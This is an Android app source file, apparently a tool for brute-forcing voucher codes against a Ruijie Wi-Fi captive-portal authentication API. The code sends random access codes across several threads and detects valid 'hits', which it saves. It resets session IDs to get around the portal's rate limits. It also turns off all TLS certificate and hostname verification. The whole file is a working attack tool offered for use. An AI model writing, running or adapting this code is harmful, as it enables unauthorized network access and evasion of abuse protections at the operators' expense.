package com.example.hlmalauncher;

import android.app.Activity;
import android.content.ClipData;
import android.content.ClipboardManager;
import android.content.Context;
import android.graphics.Color;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.media.AudioManager;
import android.media.ToneGenerator;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.os.Vibrator;
import android.view.Gravity;
import android.widget.Button;
import android.widget.CheckBox;
import android.widget.EditText;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;

import java.io.BufferedReader;
import java.io.File;
import java.io.FileWriter;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.security.SecureRandom;
import java.security.cert.X509Certificate;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Date;
import java.util.HashSet;
import java.util.List;
import java.util.Locale;
import java.util.Set;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

import javax.net.ssl.HttpsURLConnection;
import javax.net.ssl.SSLContext;
import javax.net.ssl.TrustManager;
import javax.net.ssl.X509TrustManager;

public class MainActivity extends Activity {

    private static final String DEFAULT_PORTAL_BASE = "https://portal-mm-as.ruijienetworks.com";

    private final Handler ui = new Handler(Looper.getMainLooper());
    private final SecureRandom rng = new SecureRandom();
    private final Set<String> triedCodes = new HashSet<>();
    private final List<String> hitsList = new ArrayList<>();

    private ExecutorService pool;
    private volatile boolean running = false;
    private volatile String portalBase = null;
    private volatile String sessionId = null;
    private volatile String lastErrorReason = null;
    private volatile String lastDebugLine = "No response yet.";
    private int testedCount = 0;
    private int hitsCount = 0;
    private int limitsCount = 0;
    private int errorsCount = 0;
    private int sessionUses = 0;

    private TextView sessionTv, statusHdr, statusTarget, statusStats, hitsTv, debugTv, dbTv;
    private EditText urlInput, modeInput, lenInput, preInput, thrInput, delInput;
    private CheckBox cbCont, cbSound;

    private GradientDrawable cardBg(int fill, int stroke, float radius) {
        GradientDrawable d = new GradientDrawable();
        d.setColor(fill);
        d.setCornerRadius(radius);
        d.setStroke(3, stroke);
        return d;
    }

    private GradientDrawable btnBg(int fill, int stroke, float radius) {
        GradientDrawable d = new GradientDrawable();
        d.setColor(fill);
        d.setCornerRadius(radius);
        if (stroke != 0) d.setStroke(2, stroke);
        return d;
    }

    private EditText fieldBox(String value, int bg, int stroke, int textColor) {
        EditText et = new EditText(this);
        et.setText(value);
        et.setTextColor(textColor);
        et.setTextSize(14f);
        et.setSingleLine(true);
        et.setPadding(18, 14, 18, 14);
        et.setBackground(cardBg(bg, stroke, 18f));
        return et;
    }

    private TextView miniLabel(String text, int color) {
        TextView tv = new TextView(this);
        tv.setText(text);
        tv.setTextColor(color);
        tv.setTextSize(11f);
        tv.setTypeface(Typeface.DEFAULT_BOLD);
        tv.setPadding(4, 0, 0, 6);
        return tv;
    }

    private void trustAllSsl() {
        try {
            TrustManager[] tm = new TrustManager[]{new X509TrustManager() {
                public void checkClientTrusted(X509Certificate[] c, String a) {}
                public void checkServerTrusted(X509Certificate[] c, String a) {}
                public X509Certificate[] getAcceptedIssuers() { return new X509Certificate[0]; }
            }};
            SSLContext ctx = SSLContext.getInstance("TLS");
            ctx.init(null, tm, new SecureRandom());
            HttpsURLConnection.setDefaultSSLSocketFactory(ctx.getSocketFactory());
            HttpsURLConnection.setDefaultHostnameVerifier((h, sess) -> true);
        } catch (Exception ignored) {}
    }

    private String httpRequest(String method, String targetUrl, String jsonBody, int timeoutMs) {
        HttpURLConnection conn = null;
        try {
            URL u = new URL(targetUrl);
            conn = (HttpURLConnection) u.openConnection();
            conn.setRequestMethod(method);
            conn.setConnectTimeout(timeoutMs);
            conn.setReadTimeout(timeoutMs);
            conn.setInstanceFollowRedirects(true);
            conn.setRequestProperty("User-Agent", "Mozilla/5.0 (Linux; Android 11) Mobile Safari/537.36");
            conn.setRequestProperty("Accept", "application/json, text/plain, */*");
            conn.setRequestProperty("Referer", DEFAULT_PORTAL_BASE + "/");
            if (jsonBody != null) {
                conn.setDoOutput(true);
                conn.setRequestProperty("Content-Type", "application/json; charset=UTF-8");
                try (OutputStream os = conn.getOutputStream()) {
                    os.write(jsonBody.getBytes(StandardCharsets.UTF_8));
                }
            }
            int code = conn.getResponseCode();
            InputStream is = code >= 400 ? conn.getErrorStream() : conn.getInputStream();
            String headerUrl = conn.getURL() != null ? conn.getURL().toString() : "";
            StringBuilder sb = new StringBuilder();
            if (!headerUrl.isEmpty()) sb.append("URL=").append(headerUrl).append("\n");
            if (is != null) {
                try (BufferedReader br = new BufferedReader(new InputStreamReader(is, StandardCharsets.UTF_8))) {
                    String line;
                    while ((line = br.readLine()) != null) sb.append(line);
                }
            }
            String body = sb.toString();
            if (code >= 400) {
                lastErrorReason = "HTTP " + code;
                lastDebugLine = "HTTP " + code + " -> " + trimPreview(body, 140);
                return body.isEmpty() ? null : body;
            }
            lastErrorReason = null;
            return body;
        } catch (Exception e) {
            String msg = e.getClass().getSimpleName();
            if (e.getMessage() != null && !e.getMessage().isEmpty()) {
                msg += ": " + e.getMessage();
            }
            lastErrorReason = msg;
            lastDebugLine = "ERR -> " + trimPreview(msg, 140);
            return null;
        } finally {
            if (conn != null) conn.disconnect();
        }
    }

    private String trimPreview(String s, int maxLen) {
        if (s == null) return "";
        String clean = s.replaceAll("\\s+", " ").trim();
        return clean.length() > maxLen ? clean.substring(0, maxLen) + "..." : clean;
    }

    private String extractSid(String text) {
        if (text == null || text.isEmpty()) return null;
        String[] patterns = new String[]{
                "(?:sessionId|session_id|sid|session|token|ticket|uuid)[=:\"']+([a-zA-Z0-9_-]{8,})",
                "[?&](?:sessionId|sid|token)=([a-zA-Z0-9_-]{8,})",
                "\\b([a-fA-F0-9]{24,64})\\b"
        };
        for (String p : patterns) {
            Matcher m = Pattern.compile(p, Pattern.CASE_INSENSITIVE).matcher(text.trim());
            while (m.find()) {
                String candidate = m.group(1);
                String up = candidate.toUpperCase(Locale.ROOT);
                if (!up.startsWith("VLAN") && !up.contains("VLAN")) {
                    return candidate;
                }
            }
        }
        return null;
    }

    private String extractBase(String urlOrText) {
        if (urlOrText == null) return DEFAULT_PORTAL_BASE;
        Matcher m = Pattern.compile("(https?://[^/\\s?#]+)").matcher(urlOrText);
        if (m.find()) {
            String found = m.group(1);
            if (!found.contains("connectivitycheck.gstatic.com")) {
                return found;
            }
        }
        return DEFAULT_PORTAL_BASE;
    }

    private String[] detectSession(String input) {
        String trimmed = input == null ? "" : input.trim();
        List<String> urls = new ArrayList<>();

        if (!trimmed.isEmpty()) {
            String sidFromInput = extractSid(trimmed);
            if (trimmed.startsWith("?")) {
                if (sidFromInput != null) return new String[]{DEFAULT_PORTAL_BASE, sidFromInput};
                urls.add(DEFAULT_PORTAL_BASE + "/" + trimmed);
            } else if (trimmed.contains("://")) {
                String base = extractBase(trimmed);
                if (sidFromInput != null) return new String[]{base, sidFromInput};
                urls.add(trimmed);
                urls.add(base);
            } else if (trimmed.matches("[a-fA-F0-9]{16,64}")) {
                return new String[]{DEFAULT_PORTAL_BASE, trimmed};
            } else {
                String full = "https://" + trimmed;
                String base = extractBase(full);
                if (sidFromInput != null) return new String[]{base, sidFromInput};
                urls.add(full);
                urls.add(base);
            }
        }

        urls.add("http://connectivitycheck.gstatic.com/generate_204");
        urls.add(DEFAULT_PORTAL_BASE);
        urls.add(DEFAULT_PORTAL_BASE + "/");
        urls.add(DEFAULT_PORTAL_BASE + "/portal");
        urls.add(DEFAULT_PORTAL_BASE + "/api/portal/init");

        for (String u : urls) {
            String body = httpRequest("GET", u, null, 3500);
            if (body == null) continue;
            String sid = extractSid(body);
            if (sid != null) {
                return new String[]{extractBase(body.contains("URL=") ? body : u), sid};
            }
        }
        return null;
    }

    private String genCode(String mode, int len, String prefix) {
        String p = prefix == null ? "" : prefix.trim();
        if (p.length() >= len) return p.substring(0, len);
        String chars = "0123456789";
        if ("eng".equalsIgnoreCase(mode)) chars = "abcdefghijklmnopqrstuvwxyz";
        else if ("mix".equalsIgnoreCase(mode)) chars = "abcdefghijklmnopqrstuvwxyz0123456789";
        StringBuilder sb = new StringBuilder(p);
        for (int i = p.length(); i < len; i++) {
            sb.append(chars.charAt(rng.nextInt(chars.length())));
        }
        return sb.toString();
    }

    private void playHitAlert() {
        if (!cbSound.isChecked()) return;
        try {
            ToneGenerator tg = new ToneGenerator(AudioManager.STREAM_NOTIFICATION, 100);
            tg.startTone(ToneGenerator.TONE_PROP_BEEP, 220);
        } catch (Exception ignored) {}
        try {
            Vibrator vib = (Vibrator) getSystemService(Context.VIBRATOR_SERVICE);
            if (vib != null) vib.vibrate(200);
        } catch (Exception ignored) {}
    }

    private void appendHitFile(String entry) {
        try {
            File f = new File(getFilesDir(), "hlma_hits.txt");
            try (FileWriter fw = new FileWriter(f, true)) {
                fw.write(entry + "\n");
            }
        } catch (Exception ignored) {}
    }

    private boolean isHitResponse(String low) {
        return low.contains("\"success\":true")
                || low.contains("\"authresult\":\"1\"")
                || low.contains("\"authresult\":1")
                || low.contains("\"code\":0")
                || low.contains("\"result\":\"ok\"");
    }

    private void updateUi() {
        ui.post(() -> {
            statusTarget.setText("TARGET: " + (portalBase != null ? portalBase : DEFAULT_PORTAL_BASE));
            String errSuffix = (lastErrorReason != null && !lastErrorReason.isEmpty()) ? " (" + lastErrorReason + ")" : "";
            statusStats.setText("Tested: " + testedCount + " | Hits: " + hitsCount + " | Limits: " + limitsCount + " | Errors: " + errorsCount + errSuffix);
            debugTv.setText("LOG: " + lastDebugLine);
            if (hitsList.isEmpty()) {
                hitsTv.setText("No hits captured yet.");
                dbTv.setText("No saved hits yet.");
            } else {
                StringBuilder sb = new StringBuilder();
                for (int i = hitsList.size() - 1; i >= 0; i--) {
                    sb.append(hitsList.get(i)).append("\n");
                }
                hitsTv.setText(sb.toString().trim());
                dbTv.setText(sb.toString().trim());
            }
        });
    }

    private void runLoop() {
        final String mode = modeInput.getText().toString().trim();
        final int len = Math.max(1, parseIntSafe(lenInput.getText().toString(), 6));
        final String prefix = preInput.getText().toString().trim();
        final int threads = Math.max(1, Math.min(5, parseIntSafe(thrInput.getText().toString(), 3)));
        final int delayMs = Math.max(250, parseIntSafe(delInput.getText().toString(), 1800));
        final String urlHint = urlInput.getText().toString().trim();

        if (portalBase == null) {
            portalBase = DEFAULT_PORTAL_BASE;
        }

        pool = Executors.newFixedThreadPool(threads);
        ui.post(() -> {
            statusHdr.setText("STATUS: RUNNING");
            statusHdr.setTextColor(Color.parseColor("#34D399"));
            statusTarget.setText("TARGET: " + portalBase);
        });

        while (running) {
            if (sessionId == null) {
                ui.post(() -> {
                    sessionTv.setText("  Detecting...");
                    sessionTv.setTextColor(Color.parseColor("#FACC15"));
                });
                String[] found = detectSession(urlHint);
                if (found == null) {
                    errorsCount++;
                    updateUi();
                    ui.post(() -> {
                        sessionTv.setText("  Not detected" + (lastErrorReason != null ? " (" + lastErrorReason + ")" : ""));
                        sessionTv.setTextColor(Color.parseColor("#F87171"));
                    });
                    sleepSafe(2500);
                    continue;
                }
                portalBase = found[0];
                sessionId = found[1];
                sessionUses = 0;
                ui.post(() -> {
                    sessionTv.setText("  OK: " + sessionId);
                    sessionTv.setTextColor(Color.parseColor("#34D399"));
                    statusTarget.setText("TARGET: " + portalBase);
                });
            }

            List<String> batch = new ArrayList<>();
            while (batch.size() < threads) {
                String c = genCode(mode, len, prefix);
                if (triedCodes.add(c)) batch.add(c);
            }

            for (final String code : batch) {
                if (!running) break;
                pool.submit(() -> {
                    if (!running) return;
                    String endpoint = portalBase + "/api/auth/voucher/?lang=en_US";
                    String payload = "{\"accessCode\":\"" + code + "\",\"sessionId\":\"" + sessionId + "\",\"apiVersion\":1,\"authCode\":\"ABCD\"}";
                    String body = httpRequest("POST", endpoint, payload, 5000);
                    synchronized (MainActivity.this) {
                        testedCount++;
                        if (body == null) {
                            errorsCount++;
                        } else {
                            lastDebugLine = code + " -> " + trimPreview(body, 150);
                            String low = body.toLowerCase(Locale.ROOT);
                            if (isHitResponse(low)) {
                                hitsCount++;
                                String ts = new SimpleDateFormat("HH:mm:ss", Locale.getDefault()).format(new Date());
                                String entry = code + "  [" + ts + "]";
                                hitsList.add(entry);
                                appendHitFile(entry);
                                playHitAlert();
                                if (!cbCont.isChecked()) running = false;
                            } else if (low.contains("limit") || low.contains("exceed") || low.contains("too many")) {
                                limitsCount++;
                                sessionId = null;
                                sessionUses = 0;
                                sleepSafe(5000);
                            } else if (low.contains("expired") || low.contains("invalid session") || low.contains("session timed out") || low.contains("timed out")) {
                                sessionId = null;
                                sessionUses = 0;
                            }
                        }
                        updateUi();
                    }
                });
            }

            sessionUses++;
            if (sessionUses >= 18) {
                sessionId = null;
                sessionUses = 0;
            }
            sleepSafe(delayMs);
        }

        if (pool != null) pool.shutdownNow();
        ui.post(() -> {
            statusHdr.setText("STATUS: STOPPED");
            statusHdr.setTextColor(Color.parseColor("#F87171"));
        });
    }

    private int parseIntSafe(String s, int fallback) {
        try { return Integer.parseInt(s.trim()); } catch (Exception e) { return fallback; }
    }

    private void sleepSafe(long ms) {
        try { Thread.sleep(ms); } catch (InterruptedException ignored) {}
    }

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        trustAllSsl();

        int bgNavy = Color.parseColor("#0A1020");
        int cardNavy = Color.parseColor("#111A30");
        int inputPurple = Color.parseColor("#1C1330");
        int orange = Color.parseColor("#EA580C");
        int cyan = Color.parseColor("#38BDF8");
        int purpleBorder = Color.parseColor("#9333EA");
        int textWhite = Color.parseColor("#F1F5F9");
        int textMuted = Color.parseColor("#94A3B8");

        ScrollView scroll = new ScrollView(this);
        scroll.setBackgroundColor(bgNavy);

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setPadding(22, 26, 22, 34);
        scroll.addView(root);

        LinearLayout.LayoutParams gapLp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        gapLp.setMargins(0, 16, 0, 0);

        TextView banner = new TextView(this);
        banner.setText("Standalone APK Scanner (No Termux)");
        banner.setTextColor(Color.parseColor("#FDBA74"));
        banner.setTextSize(13f);
        banner.setGravity(Gravity.CENTER);
        banner.setPadding(18, 12, 18, 12);
        banner.setBackground(cardBg(cardNavy, orange, 999f));
        root.addView(banner);

        LinearLayout tabWrap = new LinearLayout(this);
        tabWrap.setOrientation(LinearLayout.HORIZONTAL);
        tabWrap.setPadding(8, 8, 8, 8);
        tabWrap.setBackground(cardBg(Color.parseColor("#F8FAFC"), orange, 999f));
        tabWrap.setLayoutParams(gapLp);

        Button tabScanner = new Button(this);
        tabScanner.setText("SCANNER");
        tabScanner.setTextColor(Color.WHITE);
        tabScanner.setBackground(btnBg(orange, 0, 999f));
        LinearLayout.LayoutParams tabLp = new LinearLayout.LayoutParams(0, 96, 1f);
        tabScanner.setLayoutParams(tabLp);

        Button tabDb = new Button(this);
        tabDb.setText("DATABASE");
        tabDb.setTextColor(Color.parseColor("#334155"));
        tabDb.setBackground(btnBg(Color.TRANSPARENT, 0, 999f));
        tabDb.setLayoutParams(tabLp);

        tabWrap.addView(tabScanner);
        tabWrap.addView(tabDb);
        root.addView(tabWrap);

        LinearLayout scannerView = new LinearLayout(this);
        scannerView.setOrientation(LinearLayout.VERTICAL);
        scannerView.setLayoutParams(gapLp);
        root.addView(scannerView);

        LinearLayout dbView = new LinearLayout(this);
        dbView.setOrientation(LinearLayout.VERTICAL);
        dbView.setLayoutParams(gapLp);
        dbView.setVisibility(LinearLayout.GONE);
        root.addView(dbView);

        LinearLayout urlCard = new LinearLayout(this);
        urlCard.setOrientation(LinearLayout.VERTICAL);
        urlCard.setPadding(20, 18, 20, 18);
        urlCard.setBackground(cardBg(cardNavy, orange, 22f));
        urlCard.addView(miniLabel("PORTAL URL (Leave empty for Auto-Detect)", cyan));
        urlInput = fieldBox("", inputPurple, purpleBorder, textWhite);
        urlInput.setHint("http://... or sessionId URL");
        urlInput.setHintTextColor(textMuted);
        urlCard.addView(urlInput);

        LinearLayout detRow = new LinearLayout(this);
        detRow.setOrientation(LinearLayout.HORIZONTAL);
        detRow.setGravity(Gravity.CENTER_VERTICAL);
        detRow.setPadding(0, 14, 0, 0);
        Button detectBtn = new Button(this);
        detectBtn.setText("DETECT SESSION");
        detectBtn.setTextColor(Color.WHITE);
        detectBtn.setBackground(btnBg(Color.parseColor("#2563EB"), cyan, 16f));
        detectBtn.setPadding(22, 14, 22, 14);
        sessionTv = new TextView(this);
        sessionTv.setText("  Session: Not detected");
        sessionTv.setTextColor(textMuted);
        detRow.addView(detectBtn);
        detRow.addView(sessionTv);
        urlCard.addView(detRow);
        scannerView.addView(urlCard);

        LinearLayout paramCard = new LinearLayout(this);
        paramCard.setOrientation(LinearLayout.VERTICAL);
        paramCard.setPadding(20, 18, 20, 18);
        paramCard.setBackground(cardBg(cardNavy, orange, 22f));
        paramCard.setLayoutParams(gapLp);

        LinearLayout r1 = new LinearLayout(this);
        r1.setOrientation(LinearLayout.HORIZONTAL);
        LinearLayout cMode = new LinearLayout(this);
        cMode.setOrientation(LinearLayout.VERTICAL);
        LinearLayout.LayoutParams mLp = new LinearLayout.LayoutParams(0, LinearLayout.LayoutParams.WRAP_CONTENT, 1.5f);
        mLp.setMargins(0, 0, 8, 0);
        cMode.setLayoutParams(mLp);
        cMode.addView(miniLabel("MODE (num/eng/mix)", cyan));
        modeInput = fieldBox("num", inputPurple, purpleBorder, textWhite);
        cMode.addView(modeInput);

        LinearLayout cLen = new LinearLayout(this);
        cLen.setOrientation(LinearLayout.VERTICAL);
        LinearLayout.LayoutParams lLp = new LinearLayout.LayoutParams(0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f);
        lLp.setMargins(8, 0, 0, 0);
        cLen.setLayoutParams(lLp);
        cLen.addView(miniLabel("LENGTH", cyan));
        lenInput = fieldBox("7", inputPurple, purpleBorder, textWhite);
        cLen.addView(lenInput);
        r1.addView(cMode);
        r1.addView(cLen);
        paramCard.addView(r1);

        LinearLayout r2 = new LinearLayout(this);
        r2.setOrientation(LinearLayout.HORIZONTAL);
        r2.setLayoutParams(gapLp);
        preInput = fieldBox("21", inputPurple, purpleBorder, textWhite);
        thrInput = fieldBox("3", inputPurple, purpleBorder, textWhite);
        delInput = fieldBox("1800", inputPurple, purpleBorder, textWhite);
        LinearLayout.LayoutParams pLp = new LinearLayout.LayoutParams(0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f);
        pLp.setMargins(4, 0, 4, 0);
        preInput.setLayoutParams(pLp);
        thrInput.setLayoutParams(pLp);
        delInput.setLayoutParams(pLp);
        r2.addView(preInput);
        r2.addView(thrInput);
        r2.addView(delInput);
        paramCard.addView(r2);

        cbCont = new CheckBox(this);
        cbCont.setText("Continue scanning after Hit found");
        cbCont.setTextColor(textWhite);
        cbCont.setChecked(true);
        cbCont.setLayoutParams(gapLp);
        paramCard.addView(cbCont);

        cbSound = new CheckBox(this);
        cbSound.setText("Beep & Vibrate on Hit");
        cbSound.setTextColor(textWhite);
        cbSound.setChecked(true);
        paramCard.addView(cbSound);

        LinearLayout actRow = new LinearLayout(this);
        actRow.setOrientation(LinearLayout.HORIZONTAL);
        actRow.setLayoutParams(gapLp);
        Button startBtn = new Button(this);
        startBtn.setText("START SCAN");
        startBtn.setTextColor(Color.WHITE);
        startBtn.setBackground(btnBg(Color.parseColor("#10B981"), 0, 16f));
        LinearLayout.LayoutParams bLp = new LinearLayout.LayoutParams(0, 104, 1f);
        bLp.setMargins(0, 0, 8, 0);
        startBtn.setLayoutParams(bLp);

        Button stopBtn = new Button(this);
        stopBtn.setText("STOP");
        stopBtn.setTextColor(Color.WHITE);
        stopBtn.setBackground(btnBg(Color.parseColor("#EF4444"), 0, 16f));
        LinearLayout.LayoutParams bLp2 = new LinearLayout.LayoutParams(0, 104, 1f);
        bLp2.setMargins(8, 0, 0, 0);
        stopBtn.setLayoutParams(bLp2);
        actRow.addView(startBtn);
        actRow.addView(stopBtn);
        paramCard.addView(actRow);
        scannerView.addView(paramCard);

        LinearLayout stCard = new LinearLayout(this);
        stCard.setOrientation(LinearLayout.VERTICAL);
        stCard.setPadding(20, 18, 20, 18);
        stCard.setBackground(cardBg(cardNavy, orange, 22f));
        stCard.setLayoutParams(gapLp);
        statusHdr = new TextView(this);
        statusHdr.setText("STATUS: STANDBY");
        statusHdr.setTextColor(Color.parseColor("#FACC15"));
        statusHdr.setTypeface(Typeface.DEFAULT_BOLD);
        statusTarget = new TextView(this);
        statusTarget.setText("TARGET: " + DEFAULT_PORTAL_BASE);
        statusTarget.setTextColor(cyan);
        statusTarget.setTextSize(16f);
        statusStats = new TextView(this);
        statusStats.setText("Tested: 0 | Hits: 0 | Limits: 0 | Errors: 0");
        statusStats.setTextColor(textMuted);
        debugTv = new TextView(this);
        debugTv.setText("LOG: No response yet.");
        debugTv.setTextColor(Color.parseColor("#FDE68A"));
        debugTv.setTextSize(12f);
        debugTv.setPadding(0, 8, 0, 0);
        stCard.addView(statusHdr);
        stCard.addView(statusTarget);
        stCard.addView(statusStats);
        stCard.addView(debugTv);
        scannerView.addView(stCard);

        LinearLayout hitCard = new LinearLayout(this);
        hitCard.setOrientation(LinearLayout.VERTICAL);
        hitCard.setPadding(20, 18, 20, 18);
        hitCard.setBackground(cardBg(cardNavy, orange, 22f));
        hitCard.setLayoutParams(gapLp);

        LinearLayout hRow = new LinearLayout(this);
        hRow.setOrientation(LinearLayout.HORIZONTAL);
        TextView hTitle = new TextView(this);
        hTitle.setText("CAPTURED CODES");
        hTitle.setTextColor(cyan);
        hTitle.setTypeface(Typeface.DEFAULT_BOLD);
        hTitle.setLayoutParams(new LinearLayout.LayoutParams(0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f));
        Button copyBtn = new Button(this);
        copyBtn.setText("COPY");
        copyBtn.setTextColor(Color.WHITE);
        copyBtn.setBackground(btnBg(Color.parseColor("#2563EB"), 0, 12f));
        Button clrBtn = new Button(this);
        clrBtn.setText("CLEAR");
        clrBtn.setTextColor(Color.WHITE);
        clrBtn.setBackground(btnBg(inputPurple, purpleBorder, 12f));
        hRow.addView(hTitle);
        hRow.addView(copyBtn);
        hRow.addView(clrBtn);
        hitCard.addView(hRow);

        hitsTv = new TextView(this);
        hitsTv.setText("No hits captured yet.");
        hitsTv.setTextColor(Color.parseColor("#34D399"));
        hitsTv.setPadding(0, 10, 0, 0);
        hitCard.addView(hitsTv);
        scannerView.addView(hitCard);

        LinearLayout dbCard = new LinearLayout(this);
        dbCard.setOrientation(LinearLayout.VERTICAL);
        dbCard.setPadding(20, 18, 20, 18);
        dbCard.setBackground(cardBg(cardNavy, orange, 22f));
        dbTv = new TextView(this);
        dbTv.setText("No saved hits yet.");
        dbTv.setTextColor(textWhite);
        dbCard.addView(dbTv);
        dbView.addView(dbCard);

        tabScanner.setOnClickListener(v -> {
            scannerView.setVisibility(LinearLayout.VISIBLE);
            dbView.setVisibility(LinearLayout.GONE);
            tabScanner.setBackground(btnBg(orange, 0, 999f));
            tabScanner.setTextColor(Color.WHITE);
            tabDb.setBackground(btnBg(Color.TRANSPARENT, 0, 999f));
            tabDb.setTextColor(Color.parseColor("#334155"));
        });
        tabDb.setOnClickListener(v -> {
            scannerView.setVisibility(LinearLayout.GONE);
            dbView.setVisibility(LinearLayout.VISIBLE);
            tabDb.setBackground(btnBg(orange, 0, 999f));
            tabDb.setTextColor(Color.WHITE);
            tabScanner.setBackground(btnBg(Color.TRANSPARENT, 0, 999f));
            tabScanner.setTextColor(Color.parseColor("#334155"));
        });

        detectBtn.setOnClickListener(v -> {
            sessionTv.setText("  Detecting...");
            sessionTv.setTextColor(Color.parseColor("#FACC15"));
            new Thread(() -> {
                String[] found = detectSession(urlInput.getText().toString());
                ui.post(() -> {
                    if (found != null) {
                        portalBase = found[0];
                        sessionId = found[1];
                        sessionTv.setText("  OK: " + sessionId);
                        sessionTv.setTextColor(Color.parseColor("#34D399"));
                        statusTarget.setText("TARGET: " + portalBase);
                    } else {
                        portalBase = DEFAULT_PORTAL_BASE;
                        statusTarget.setText("TARGET: " + portalBase);
                        sessionTv.setText("  Not detected" + (lastErrorReason != null ? " (" + lastErrorReason + ")" : ""));
                        sessionTv.setTextColor(Color.parseColor("#F87171"));
                    }
                });
            }).start();
        });

        startBtn.setOnClickListener(v -> {
            if (running) return;
            running = true;
            new Thread(this::runLoop).start();
        });

        stopBtn.setOnClickListener(v -> running = false);

        copyBtn.setOnClickListener(v -> {
            ClipboardManager cm = (ClipboardManager) getSystemService(Context.CLIPBOARD_SERVICE);
            if (cm != null) {
                cm.setPrimaryClip(ClipData.newPlainText("hits", hitsTv.getText().toString()));
                Toast.makeText(MainActivity.this, "Copied", Toast.LENGTH_SHORT).show();
            }
        });

        clrBtn.setOnClickListener(v -> {
            hitsList.clear();
            updateUi();
        });

        setContentView(scroll);
    }
}
